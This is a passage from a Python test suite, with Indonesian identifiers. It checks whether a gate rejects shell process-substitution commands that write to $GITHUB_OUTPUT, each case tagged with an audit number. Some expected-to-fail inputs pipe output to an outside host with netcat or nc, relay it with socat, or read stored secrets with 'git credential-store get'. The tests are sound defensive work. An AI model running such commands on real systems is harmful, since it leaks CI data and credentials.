                        "expect -c 'puts x': gerbang lolos (Audit 1145)", True)

    skenario_substitusi(tmp, 'sub313',
                        '> >(expect -D 0 -f -; cat >> "$GITHUB_OUTPUT")',
                        'expect -D 0 -f -: gerbang gagal (Audit 1146)', False)

    skenario_substitusi(tmp, 'sub314',
                        '> >(expect -D 0 -f skrip.exp; cat >> "$GITHUB_OUTPUT")',
                        'expect -D 0 -f skrip.exp: gerbang lolos (Audit 1146)', True)

    skenario_substitusi(tmp, 'sub315',
                        '> >(diff - --label --help berkas; cat >> "$GITHUB_OUTPUT")',
                        'diff - --label --help berkas: gerbang gagal (Audit 1147)', False)

    skenario_substitusi(tmp, 'sub316',
                        '> >(csplit - -f --help 2; cat >> "$GITHUB_OUTPUT")',
                        'csplit - -f --help 2: gerbang gagal (Audit 1147)', False)

    skenario_substitusi(tmp, 'sub317',
                        '> >(diff - --help; cat >> "$GITHUB_OUTPUT")',
                        'diff - --help: gerbang lolos (Audit 1147)', True)

    skenario_substitusi(tmp, 'sub318',
                        '> >(openssl dgst -sha256 -hmac kunci; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst -sha256 -hmac kunci: gerbang gagal (Audit 1148)', False)

    skenario_substitusi(tmp, 'sub319',
                        '> >(openssl dgst -sha256 -sigopt rsa_padding_mode:pss; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst -sha256 -sigopt rsa_padding_mode:pss: gerbang gagal (Audit 1148)', False)

    skenario_substitusi(tmp, 'sub320',
                        '> >(openssl dgst -sha256 berkas; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst -sha256 berkas: gerbang lolos (Audit 1148)', True)

    skenario_substitusi(tmp, 'sub321',
                        '> >(openssl verify -verify_hostname contoh.com; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify -verify_hostname contoh.com: gerbang gagal (Audit 1149)', False)

    skenario_substitusi(tmp, 'sub322',
                        '> >(openssl verify -CAfile ca.pem -verify_email a@b.c; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify -CAfile ca.pem -verify_email a@b.c: gerbang gagal (Audit 1149)', False)

    skenario_substitusi(tmp, 'sub323',
                        '> >(openssl verify -verify_hostname contoh.com sert.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl verify -verify_hostname contoh.com sert.pem: gerbang lolos (Audit 1149)', True)

    skenario_substitusi(tmp, 'sub324',
                        '> >(gpg --verify - data.txt; cat >> "$GITHUB_OUTPUT")',
                        'gpg --verify - data.txt: gerbang gagal (Audit 1150)', False)

    skenario_substitusi(tmp, 'sub325',
                        '> >(gpg --verify sig.asc data.txt; cat >> "$GITHUB_OUTPUT")',
                        'gpg --verify sig.asc data.txt: gerbang lolos (Audit 1150)', True)

    skenario_substitusi(tmp, 'sub326',
                        '> >(tar -t -T daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'tar -t -T daftar.txt: gerbang gagal (Audit 1151)', False)

    skenario_substitusi(tmp, 'sub327',
                        '> >(tar -x -T daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'tar -x -T daftar.txt: gerbang gagal (Audit 1151)', False)

    skenario_substitusi(tmp, 'sub328',
                        '> >(tar -t -f arsip.tar -T daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'tar -t -f arsip.tar -T daftar.txt: gerbang lolos (Audit 1151)', True)

    skenario_substitusi(tmp, 'sub329',
                        '> >(tar -t -f; cat >> "$GITHUB_OUTPUT")',
                        'tar -t -f: gerbang lolos (Audit 1152)', True)

    skenario_substitusi(tmp, 'sub330',
                        '> >(tar -tf; cat >> "$GITHUB_OUTPUT")',
                        'tar -tf: gerbang lolos (Audit 1152)', True)

    skenario_substitusi(tmp, 'sub331',
                        '> >(unshare --propagation private; cat >> "$GITHUB_OUTPUT")',
                        'unshare --propagation private: gerbang gagal (Audit 1153)', False)

    skenario_substitusi(tmp, 'sub332',
                        '> >(unshare --propagation private sort berkas; cat >> "$GITHUB_OUTPUT")',
                        'unshare --propagation private sort berkas: gerbang lolos (Audit 1153)', True)

    skenario_substitusi(tmp, 'sub333',
                        '> >(diff - berkas \'\'<pengganti.txt; cat >> "$GITHUB_OUTPUT")',
                        "diff - berkas ''<pengganti.txt: gerbang lolos (Audit 1154)", True)

    skenario_substitusi(tmp, 'sub334',
                        '> >(setpriv --reuid=1000 --regid=1000 --clear-groups cat; cat >> "$GITHUB_OUTPUT")',
                        'setpriv --reuid=1000 --regid=1000 --clear-groups cat: gerbang gagal (Audit 1155)', False)

    skenario_substitusi(tmp, 'sub335',
                        '> >(setpriv --reuid=1000 sort berkas; cat >> "$GITHUB_OUTPUT")',
                        'setpriv --reuid=1000 sort berkas: gerbang lolos (Audit 1155)', True)

    skenario_substitusi(tmp, 'sub336',
                        '> >(prlimit --nproc=100 cat; cat >> "$GITHUB_OUTPUT")',
                        'prlimit --nproc=100 cat: gerbang gagal (Audit 1156)', False)

    skenario_substitusi(tmp, 'sub337',
                        '> >(prlimit --pid 123; cat >> "$GITHUB_OUTPUT")',
                        'prlimit --pid 123: gerbang lolos (Audit 1156)', True)

    skenario_substitusi(tmp, 'sub338',
                        '> >(netcat contoh.com 80; cat >> "$GITHUB_OUTPUT")',
                        'netcat contoh.com 80: gerbang gagal (Audit 1157)', False)

    skenario_substitusi(tmp, 'sub339',
                        '> >(nc.openbsd contoh.com 80; cat >> "$GITHUB_OUTPUT")',
                        'nc.openbsd contoh.com 80: gerbang gagal (Audit 1157)', False)

    skenario_substitusi(tmp, 'sub340',
                        '> >(rbash; cat >> "$GITHUB_OUTPUT")',
                        'rbash: gerbang gagal (Audit 1158)', False)

    skenario_substitusi(tmp, 'sub341',
                        '> >(rzsh; cat >> "$GITHUB_OUTPUT")',
                        'rzsh: gerbang gagal (Audit 1158)', False)

    skenario_substitusi(tmp, 'sub342',
                        '> >(python3.12; cat >> "$GITHUB_OUTPUT")',
                        'python3.12: gerbang gagal (Audit 1159)', False)

    skenario_substitusi(tmp, 'sub343',
                        '> >(tclsh8.6; cat >> "$GITHUB_OUTPUT")',
                        'tclsh8.6: gerbang gagal (Audit 1159)', False)

    skenario_substitusi(tmp, 'sub344',
                        '> >(tclsh8.6 skrip.tcl; cat >> "$GITHUB_OUTPUT")',
                        'tclsh8.6 skrip.tcl: gerbang lolos (Audit 1159)', True)

    skenario_substitusi(tmp, 'sub345',
                        '> >(openssl dsa; cat >> "$GITHUB_OUTPUT")',
                        'openssl dsa: gerbang gagal (Audit 1160)', False)

    skenario_substitusi(tmp, 'sub346',
                        '> >(openssl pkcs12; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkcs12: gerbang gagal (Audit 1160)', False)

    skenario_substitusi(tmp, 'sub347',
                        '> >(openssl crl2pkcs7; cat >> "$GITHUB_OUTPUT")',
                        'openssl crl2pkcs7: gerbang gagal (Audit 1160)', False)

    skenario_substitusi(tmp, 'sub348',
                        '> >(openssl dsa -in kunci.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl dsa -in kunci.pem: gerbang lolos (Audit 1160)', True)

    skenario_substitusi(tmp, 'sub349',
                        '> >(openssl rsautl -sign -inkey k.pem; cat >> "$GITHUB_OUTPUT")',
                        'openssl rsautl -sign -inkey k.pem: gerbang gagal (Audit 1161)', False)

    skenario_substitusi(tmp, 'sub350',
                        '> >(openssl rsautl -sign -inkey k.pem -in data.bin; cat >> "$GITHUB_OUTPUT")',
                        'openssl rsautl -sign -inkey k.pem -in data.bin: gerbang lolos (Audit 1161)', True)

    skenario_substitusi(tmp, 'sub351',
                        '> >(git commit-tree abc123; cat >> "$GITHUB_OUTPUT")',
                        'git commit-tree abc123: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub352',
                        '> >(git interpret-trailers; cat >> "$GITHUB_OUTPUT")',
                        'git interpret-trailers: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub353',
                        '> >(git mailinfo msg patch; cat >> "$GITHUB_OUTPUT")',
                        'git mailinfo msg patch: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub354',
                        '> >(git mailsplit -o/tmp/x; cat >> "$GITHUB_OUTPUT")',
                        'git mailsplit -o/tmp/x: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub355',
                        '> >(git mailsplit; cat >> "$GITHUB_OUTPUT")',
                        'git mailsplit: gerbang lolos (Audit 1162)', True)

    skenario_substitusi(tmp, 'sub356',
                        '> >(git pack-objects dasar; cat >> "$GITHUB_OUTPUT")',
                        'git pack-objects dasar: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub357',
                        '> >(git column --mode=column; cat >> "$GITHUB_OUTPUT")',
                        'git column --mode=column: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub358',
                        '> >(git imap-send; cat >> "$GITHUB_OUTPUT")',
                        'git imap-send: gerbang gagal (Audit 1162)', False)

    skenario_substitusi(tmp, 'sub359',
                        '> >(git rev-list --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git rev-list --stdin: gerbang gagal (Audit 1163)', False)

    skenario_substitusi(tmp, 'sub360',
                        '> >(git check-mailmap --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git check-mailmap --stdin: gerbang gagal (Audit 1163)', False)

    skenario_substitusi(tmp, 'sub361',
                        '> >(git credential-store get; cat >> "$GITHUB_OUTPUT")',
                        'git credential-store get: gerbang gagal (Audit 1163)', False)

    skenario_substitusi(tmp, 'sub362',
                        '> >(git rev-list HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git rev-list HEAD: gerbang lolos (Audit 1163)', True)

    skenario_substitusi(tmp, 'sub363',
                        '> >(sort --key 2; cat >> "$GITHUB_OUTPUT")',
                        'sort --key 2: gerbang gagal (Audit 1164)', False)

    skenario_substitusi(tmp, 'sub364',
                        '> >(uniq --skip-chars 2; cat >> "$GITHUB_OUTPUT")',
                        'uniq --skip-chars 2: gerbang gagal (Audit 1165)', False)

    skenario_substitusi(tmp, 'sub365',
                        '> >(tail --sleep-interval 1; cat >> "$GITHUB_OUTPUT")',
                        'tail --sleep-interval 1: gerbang gagal (Audit 1166)', False)

    skenario_substitusi(tmp, 'sub366',
                        '> >(pr -d berkas; cat >> "$GITHUB_OUTPUT")',
                        'pr -d berkas: gerbang lolos (Audit 1167)', True)

    skenario_substitusi(tmp, 'sub367',
                        '> >(pr -D %Y; cat >> "$GITHUB_OUTPUT")',
                        'pr -D %Y: gerbang gagal (Audit 1167)', False)

    skenario_substitusi(tmp, 'sub368',
                        '> >(strings -T elf64-x86-64; cat >> "$GITHUB_OUTPUT")',
                        'strings -T elf64-x86-64: gerbang gagal (Audit 1168)', False)

    skenario_substitusi(tmp, 'sub369',
                        '> >(split --filter cat -l 1 -; cat >> "$GITHUB_OUTPUT")',
                        'split --filter cat -l 1 -: gerbang gagal (Audit 1169)', False)

    skenario_substitusi(tmp, 'sub370',
                        '> >(logger --msgid abc; cat >> "$GITHUB_OUTPUT")',
                        'logger --msgid abc: gerbang gagal (Audit 1170)', False)

    skenario_substitusi(tmp, 'sub371',
                        '> >(cksum -a blake2b -l 32; cat >> "$GITHUB_OUTPUT")',
                        'cksum -a blake2b -l 32: gerbang gagal (Audit 1171)', False)

    skenario_substitusi(tmp, 'sub372',
                        '> >(xz -F lzma -c; cat >> "$GITHUB_OUTPUT")',
                        'xz -F lzma -c: gerbang gagal (Audit 1172)', False)

    skenario_substitusi(tmp, 'sub373',
                        '> >(unxz -F lzma; cat >> "$GITHUB_OUTPUT")',
                        'unxz -F lzma: gerbang gagal (Audit 1172)', False)

    skenario_substitusi(tmp, 'sub374',
                        '> >(od --endian little; cat >> "$GITHUB_OUTPUT")',
                        'od --endian little: gerbang gagal (Audit 1173)', False)

    skenario_substitusi(tmp, 'sub375',
                        '> >(ptx -o daftar; cat >> "$GITHUB_OUTPUT")',
                        'ptx -o daftar: gerbang gagal (Audit 1174)', False)

    skenario_substitusi(tmp, 'sub376',
                        '> >(sqlite3 -newline X berkas.db; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -newline X berkas.db: gerbang gagal (Audit 1175)', False)

    skenario_substitusi(tmp, 'sub377',
                        '> >(sqlite3 berkas.db \'select 1\'; cat >> "$GITHUB_OUTPUT")',
                        "sqlite3 berkas.db 'select 1': gerbang lolos (Audit 1175)", True)

    skenario_substitusi(tmp, 'sub378',
                        '> >(grep --group-separator SEP pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --group-separator SEP pola: gerbang gagal (Audit 1176)', False)

    skenario_substitusi(tmp, 'sub379',
                        '> >(tar -t --help; cat >> "$GITHUB_OUTPUT")',
                        'tar -t --help: gerbang lolos (Audit 1180)', True)

    skenario_substitusi(tmp, 'sub380',
                        '> >(more -f --help; cat >> "$GITHUB_OUTPUT")',
                        'more -f --help: gerbang lolos (Audit 1180)', True)

    skenario_substitusi(tmp, 'sub381',
                        '> >(sqlite3 -init --help contoh.db; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -init --help contoh.db: gerbang gagal (Audit 1181)', False)

    skenario_substitusi(tmp, 'sub382',
                        '> >(expect -c \'puts x\' -; cat >> "$GITHUB_OUTPUT")',
                        "expect -c 'puts x' -: gerbang gagal (Audit 1182)", False)

    skenario_substitusi(tmp, 'sub383',
                        '> >(tclsh8.6 -encoding utf-8; cat >> "$GITHUB_OUTPUT")',
                        'tclsh8.6 -encoding utf-8: gerbang gagal (Audit 1183)', False)

    skenario_substitusi(tmp, 'sub384',
                        '> >(git column --indent xx; cat >> "$GITHUB_OUTPUT")',
                        'git column --indent xx: gerbang gagal (Audit 1184)', False)

    skenario_substitusi(tmp, 'sub385',
                        '> >(git check-mailmap; cat >> "$GITHUB_OUTPUT")',
                        'git check-mailmap: gerbang lolos (Audit 1185)', True)

    skenario_substitusi(tmp, 'sub386',
                        '> >(git credential-store; cat >> "$GITHUB_OUTPUT")',
                        'git credential-store: gerbang lolos (Audit 1186)', True)

    skenario_substitusi(tmp, 'sub387',
                        '> >(tar -t -f - -T; cat >> "$GITHUB_OUTPUT")',
                        'tar -t -f - -T: gerbang lolos (Audit 1187)', True)

    skenario_substitusi(tmp, 'sub388',
                        '> >(tar -t --files-from=; cat >> "$GITHUB_OUTPUT")',
                        'tar -t --files-from=: gerbang lolos (Audit 1188)', True)

    skenario_substitusi(tmp, 'sub389',
                        '> >(prlimit --pid 1 cat; cat >> "$GITHUB_OUTPUT")',
                        'prlimit --pid 1 cat: gerbang lolos (Audit 1189)', True)

    skenario_substitusi(tmp, 'sub390',
                        '> >(funzip; cat >> "$GITHUB_OUTPUT")',
                        'funzip: gerbang gagal (Audit 1191)', False)

    skenario_substitusi(tmp, 'sub391',
                        '> >(json_pp; cat >> "$GITHUB_OUTPUT")',
                        'json_pp: gerbang gagal (Audit 1192)', False)

    skenario_substitusi(tmp, 'sub392',
                        '> >(pdftotext - -; cat >> "$GITHUB_OUTPUT")',
                        'pdftotext - -: gerbang gagal (Audit 1193)', False)

    skenario_substitusi(tmp, 'sub393',
                        '> >(newgrp; cat >> "$GITHUB_OUTPUT")',
                        'newgrp: gerbang gagal (Audit 1194)', False)

    skenario_substitusi(tmp, 'sub394',
                        '> >(nft -f -; cat >> "$GITHUB_OUTPUT")',
                        'nft -f -: gerbang gagal (Audit 1195)', False)

    skenario_substitusi(tmp, 'sub395',
                        '> >(iptables-restore; cat >> "$GITHUB_OUTPUT")',
                        'iptables-restore: gerbang gagal (Audit 1196)', False)

    skenario_substitusi(tmp, 'sub396',
                        '> >(ip6tables-restore --table filter; cat >> "$GITHUB_OUTPUT")',
                        'ip6tables-restore --table filter: gerbang gagal (Audit 1196)', False)

    skenario_substitusi(tmp, 'sub397',
                        '> >(ip -batch -; cat >> "$GITHUB_OUTPUT")',
                        'ip -batch -: gerbang gagal (Audit 1197)', False)

    skenario_substitusi(tmp, 'sub398',
                        '> >(tc -batch daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'tc -batch daftar.txt: gerbang lolos (Audit 1197)', True)

    skenario_substitusi(tmp, 'sub399',
                        '> >(dpkg --set-selections; cat >> "$GITHUB_OUTPUT")',
                        'dpkg --set-selections: gerbang gagal (Audit 1198)', False)

    skenario_substitusi(tmp, 'sub400',
                        '> >(lzcat; cat >> "$GITHUB_OUTPUT")',
                        'lzcat: gerbang gagal (Audit 1199)', False)

    skenario_substitusi(tmp, 'sub401',
                        '> >(file -; cat >> "$GITHUB_OUTPUT")',
                        'file -: gerbang gagal (Audit 1200)', False)

    skenario_substitusi(tmp, 'sub402',
                        '> >(file -f -; cat >> "$GITHUB_OUTPUT")',
                        'file -f -: gerbang gagal (Audit 1200)', False)

    skenario_substitusi(tmp, 'sub403',
                        '> >(date -f -; cat >> "$GITHUB_OUTPUT")',
                        'date -f -: gerbang gagal (Audit 1201)', False)

    skenario_substitusi(tmp, 'sub404',
                        '> >(sysctl -p -; cat >> "$GITHUB_OUTPUT")',
                        'sysctl -p -: gerbang gagal (Audit 1202)', False)

    skenario_substitusi(tmp, 'sub405',
                        '> >(ssh-agent cat; cat >> "$GITHUB_OUTPUT")',
                        'ssh-agent cat: gerbang gagal (Audit 1203)', False)

    skenario_substitusi(tmp, 'sub406',
                        '> >(bun repl; cat >> "$GITHUB_OUTPUT")',
                        'bun repl: gerbang gagal (Audit 1204)', False)

    skenario_substitusi(tmp, 'sub407',
                        '> >(bun; cat >> "$GITHUB_OUTPUT")',
                        'bun: gerbang lolos (Audit 1204)', True)

    skenario_substitusi(tmp, 'sub408',
                        '> >(git am; cat >> "$GITHUB_OUTPUT")',
                        'git am: gerbang gagal (Audit 1205)', False)

    skenario_substitusi(tmp, 'sub409',
                        '> >(git shortlog; cat >> "$GITHUB_OUTPUT")',
                        'git shortlog: gerbang gagal (Audit 1205)', False)

    skenario_substitusi(tmp, 'sub410',
                        '> >(git update-ref --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git update-ref --stdin: gerbang gagal (Audit 1206)', False)

    skenario_substitusi(tmp, 'sub411',
                        '> >(git name-rev --stdin; cat >> "$GITHUB_OUTPUT")',
                        'git name-rev --stdin: gerbang gagal (Audit 1206)', False)

    skenario_substitusi(tmp, 'sub412',
                        '> >(git notes add -F - HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git notes add -F - HEAD: gerbang gagal (Audit 1207)', False)

    skenario_substitusi(tmp, 'sub413',
                        '> >(git add --pathspec-from-file=-; cat >> "$GITHUB_OUTPUT")',
                        'git add --pathspec-from-file=-: gerbang gagal (Audit 1207)', False)

    skenario_substitusi(tmp, 'sub414',
                        '> >(pr --columns 2; cat >> "$GITHUB_OUTPUT")',
                        'pr --columns 2: gerbang gagal (Audit 1208)', False)

    skenario_substitusi(tmp, 'sub415',
                        '> >(pr -n berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'pr -n berkas.txt: gerbang lolos (Audit 1208)', True)

    skenario_substitusi(tmp, 'sub416',
                        '> >(nl --section-delimiter xx; cat >> "$GITHUB_OUTPUT")',
                        'nl --section-delimiter xx: gerbang gagal (Audit 1209)', False)

    skenario_substitusi(tmp, 'sub417',
                        '> >(ptx -g 3; cat >> "$GITHUB_OUTPUT")',
                        'ptx -g 3: gerbang gagal (Audit 1210)', False)

    skenario_substitusi(tmp, 'sub418',
                        '> >(ptx -G berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'ptx -G berkas.txt: gerbang lolos (Audit 1210)', True)

    skenario_substitusi(tmp, 'sub419',
                        '> >(wall -t 5; cat >> "$GITHUB_OUTPUT")',
                        'wall -t 5: gerbang gagal (Audit 1211)', False)

    skenario_substitusi(tmp, 'sub420',
                        '> >(logger --id pesan; cat >> "$GITHUB_OUTPUT")',
                        'logger --id pesan: gerbang lolos (Audit 1212)', True)

    skenario_substitusi(tmp, 'sub421',
                        '> >(lzma -F lzma -c; cat >> "$GITHUB_OUTPUT")',
                        'lzma -F lzma -c: gerbang gagal (Audit 1213)', False)

    skenario_substitusi(tmp, 'sub422',
                        '> >(zcat --suffix .zz; cat >> "$GITHUB_OUTPUT")',
                        'zcat --suffix .zz: gerbang gagal (Audit 1213)', False)

    skenario_substitusi(tmp, 'sub423',
                        '> >(openssl dgst -list; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst -list: gerbang lolos (Audit 1214)', True)

    skenario_substitusi(tmp, 'sub424',
                        '> >(openssl enc -ciphers; cat >> "$GITHUB_OUTPUT")',
                        'openssl enc -ciphers: gerbang lolos (Audit 1214)', True)

    skenario_substitusi(tmp, 'sub425',
                        '> >(openssl x509 -in -; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509 -in -: gerbang lolos (Audit 1215)', True)

    skenario_substitusi(tmp, 'sub426',
                        '> >(openssl x509; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509: gerbang gagal (Audit 1215)', False)

    skenario_substitusi(tmp, 'sub427',
                        '> >(openssl pkcs7 -in -; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkcs7 -in -: gerbang gagal (Audit 1215)', False)

    skenario_substitusi(tmp, 'sub428',
                        '> >(less -f --help; cat >> "$GITHUB_OUTPUT")',
                        'less -f --help: gerbang lolos (Audit 1216)', True)

    skenario_substitusi(tmp, 'sub429',
                        '> >(patch -t --help; cat >> "$GITHUB_OUTPUT")',
                        'patch -t --help: gerbang lolos (Audit 1217)', True)

    skenario_substitusi(tmp, 'sub430',
                        '> >(git check-mailmap -; cat >> "$GITHUB_OUTPUT")',
                        'git check-mailmap -: gerbang lolos (Audit 1218)', True)

    skenario_substitusi(tmp, 'sub431',
                        '> >(git check-mailmap --stdin -; cat >> "$GITHUB_OUTPUT")',
                        'git check-mailmap --stdin -: gerbang lolos (Audit 1219)', True)

    skenario_substitusi(tmp, 'sub432',
                        '> >(git credential-store --file get; cat >> "$GITHUB_OUTPUT")',
                        'git credential-store --file get: gerbang lolos (Audit 1220)', True)

    skenario_substitusi(tmp, 'sub433',
                        '> >(git credential-store get; cat >> "$GITHUB_OUTPUT")',
                        'git credential-store get: gerbang gagal (Audit 1220)', False)

    skenario_substitusi(tmp, 'sub434',
                        '> >(git am --exclude foo; cat >> "$GITHUB_OUTPUT")',
                        'git am --exclude foo: gerbang gagal (Audit 1221)', False)

    skenario_substitusi(tmp, 'sub435',
                        '> >(git shortlog -w HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git shortlog -w HEAD: gerbang lolos (Audit 1222)', True)

    skenario_substitusi(tmp, 'sub436',
                        '> >(git shortlog --group author; cat >> "$GITHUB_OUTPUT")',
                        'git shortlog --group author: gerbang gagal (Audit 1223)', False)

    skenario_substitusi(tmp, 'sub437',
                        '> >(git check-ignore --stdin berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'git check-ignore --stdin berkas.txt: gerbang lolos (Audit 1224)', True)

    skenario_substitusi(tmp, 'sub438',
                        '> >(git notes add -F- HEAD; cat >> "$GITHUB_OUTPUT")',
                        'git notes add -F- HEAD: gerbang gagal (Audit 1225)', False)

    skenario_substitusi(tmp, 'sub439',
                        '> >(git add --pathspec-from-file -; cat >> "$GITHUB_OUTPUT")',
                        'git add --pathspec-from-file -: gerbang gagal (Audit 1226)', False)

    skenario_substitusi(tmp, 'sub440',
                        '> >(git rev-list --pathspec-from-file=-; cat >> "$GITHUB_OUTPUT")',
                        'git rev-list --pathspec-from-file=-: gerbang lolos (Audit 1227)', True)

    skenario_substitusi(tmp, 'sub441',
                        '> >(prlimit tail --pid 999999; cat >> "$GITHUB_OUTPUT")',
                        'prlimit tail --pid 999999: gerbang gagal (Audit 1228)', False)

    skenario_substitusi(tmp, 'sub442',
                        '> >(prlimit --pid 999999; cat >> "$GITHUB_OUTPUT")',
                        'prlimit --pid 999999: gerbang lolos (Audit 1228)', True)

    skenario_substitusi(tmp, 'sub443',
                        '> >(file - -f daftar.txt; cat >> "$GITHUB_OUTPUT")',
                        'file - -f daftar.txt: gerbang gagal (Audit 1229)', False)

    skenario_substitusi(tmp, 'sub444',
                        '> >(date -f-; cat >> "$GITHUB_OUTPUT")',
                        'date -f-: gerbang gagal (Audit 1230)', False)

    skenario_substitusi(tmp, 'sub445',
                        '> >(sysctl -p berkas.conf -p -; cat >> "$GITHUB_OUTPUT")',
                        'sysctl -p berkas.conf -p -: gerbang gagal (Audit 1231)', False)

    skenario_substitusi(tmp, 'sub446',
                        '> >(pdftotext -cfg - berkas.pdf; cat >> "$GITHUB_OUTPUT")',
                        'pdftotext -cfg - berkas.pdf: gerbang lolos (Audit 1232)', True)

    skenario_substitusi(tmp, 'sub447',
                        '> >(nft -f-; cat >> "$GITHUB_OUTPUT")',
                        'nft -f-: gerbang gagal (Audit 1233)', False)

    skenario_substitusi(tmp, 'sub448',
                        '> >(pr -s berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'pr -s berkas.txt: gerbang lolos (Audit 1234)', True)

    skenario_substitusi(tmp, 'sub449',
                        '> >(pr --separator berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'pr --separator berkas.txt: gerbang lolos (Audit 1234)', True)

    skenario_substitusi(tmp, 'sub450',
                        '> >(ptx -F xx; cat >> "$GITHUB_OUTPUT")',
                        'ptx -F xx: gerbang gagal (Audit 1235)', False)

    skenario_substitusi(tmp, 'sub451',
                        '> >(wall -g users; cat >> "$GITHUB_OUTPUT")',
                        'wall -g users: gerbang gagal (Audit 1236)', False)

    skenario_substitusi(tmp, 'sub452',
                        '> >(xzcat --suffix .zz; cat >> "$GITHUB_OUTPUT")',
                        'xzcat --suffix .zz: gerbang gagal (Audit 1237)', False)

    skenario_substitusi(tmp, 'sub453',
                        '> >(lzcat --suffix .zz; cat >> "$GITHUB_OUTPUT")',
                        'lzcat --suffix .zz: gerbang gagal (Audit 1238)', False)

    skenario_substitusi(tmp, 'sub454',
                        '> >(openssl x509 -in /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'openssl x509 -in /dev/stdin: gerbang gagal (Audit 1239)', False)

    skenario_substitusi(tmp, 'sub455',
                        '> >(openssl pkcs7 -in /dev/stdin; cat >> "$GITHUB_OUTPUT")',
                        'openssl pkcs7 -in /dev/stdin: gerbang gagal (Audit 1239)', False)

    skenario_substitusi(tmp, 'sub456',
                        '> >(openssl dgst --list; cat >> "$GITHUB_OUTPUT")',
                        'openssl dgst --list: gerbang lolos (Audit 1240)', True)

    skenario_substitusi(tmp, 'sub457',
                        '> >(od -S 3; cat >> "$GITHUB_OUTPUT")',
                        'od -S 3: gerbang gagal (Audit 1241)', False)

    skenario_substitusi(tmp, 'sub458',
                        '> >(od -w berkas.txt; cat >> "$GITHUB_OUTPUT")',
                        'od -w berkas.txt: gerbang lolos (Audit 1241)', True)

    skenario_substitusi(tmp, 'sub459',
                        '> >(od +16; cat >> "$GITHUB_OUTPUT")',
                        'od +16: gerbang gagal (Audit 1241)', False)

    skenario_substitusi(tmp, 'sub460',
                        '> >(strings -s X; cat >> "$GITHUB_OUTPUT")',
                        'strings -s X: gerbang gagal (Audit 1242)', False)

    skenario_substitusi(tmp, 'sub461',
                        '> >(strings -U d; cat >> "$GITHUB_OUTPUT")',
                        'strings -U d: gerbang gagal (Audit 1242)', False)

    skenario_substitusi(tmp, 'sub462',
                        '> >(json_pp -f json; cat >> "$GITHUB_OUTPUT")',
                        'json_pp -f json: gerbang gagal (Audit 1243)', False)

    skenario_substitusi(tmp, 'sub463',
                        '> >(zgrep pola; cat >> "$GITHUB_OUTPUT")',
                        'zgrep pola: gerbang gagal (Audit 1244)', False)

    skenario_substitusi(tmp, 'sub464',
                        '> >(xzgrep pola; cat >> "$GITHUB_OUTPUT")',
                        'xzgrep pola: gerbang gagal (Audit 1244)', False)

    skenario_substitusi(tmp, 'sub465',
                        '> >(shasum; cat >> "$GITHUB_OUTPUT")',
                        'shasum: gerbang gagal (Audit 1245)', False)

    skenario_substitusi(tmp, 'sub466',
                        '> >(md5sum.textutils; cat >> "$GITHUB_OUTPUT")',
                        'md5sum.textutils: gerbang gagal (Audit 1245)', False)

    skenario_substitusi(tmp, 'sub467',
                        '> >(uconv -f UTF-8 -t UTF-8; cat >> "$GITHUB_OUTPUT")',
                        'uconv -f UTF-8 -t UTF-8: gerbang gagal (Audit 1246)', False)

    skenario_substitusi(tmp, 'sub468',
                        '> >(piconv -f utf8 -t utf8; cat >> "$GITHUB_OUTPUT")',
                        'piconv -f utf8 -t utf8: gerbang gagal (Audit 1247)', False)

    skenario_substitusi(tmp, 'sub469',
                        '> >(pod2text; cat >> "$GITHUB_OUTPUT")',
                        'pod2text: gerbang gagal (Audit 1248)', False)

    skenario_substitusi(tmp, 'sub470',
                        '> >(sdiff berkas.txt -; cat >> "$GITHUB_OUTPUT")',
                        'sdiff berkas.txt -: gerbang gagal (Audit 1249)', False)

    skenario_substitusi(tmp, 'sub471',
                        '> >(socat1 - -; cat >> "$GITHUB_OUTPUT")',
                        'socat1 - -: gerbang gagal (Audit 1250)', False)

    skenario_substitusi(tmp, 'sub472',
                        '> >(nodejs; cat >> "$GITHUB_OUTPUT")',
                        'nodejs: gerbang gagal (Audit 1251)', False)

    skenario_substitusi(tmp, 'sub473',
                        '> >(gmake -f -; cat >> "$GITHUB_OUTPUT")',
                        'gmake -f -: gerbang gagal (Audit 1252)', False)

    skenario_substitusi(tmp, 'sub474',
                        '> >(setarch x86_64 cat; cat >> "$GITHUB_OUTPUT")',
                        'setarch x86_64 cat: gerbang gagal (Audit 1253)', False)

    skenario_substitusi(tmp, 'sub475',
                        '> >(linux64 cat; cat >> "$GITHUB_OUTPUT")',
                        'linux64 cat: gerbang gagal (Audit 1253)', False)

    skenario_substitusi(tmp, 'sub476',
                        '> >(uclampset -m 0 cat; cat >> "$GITHUB_OUTPUT")',
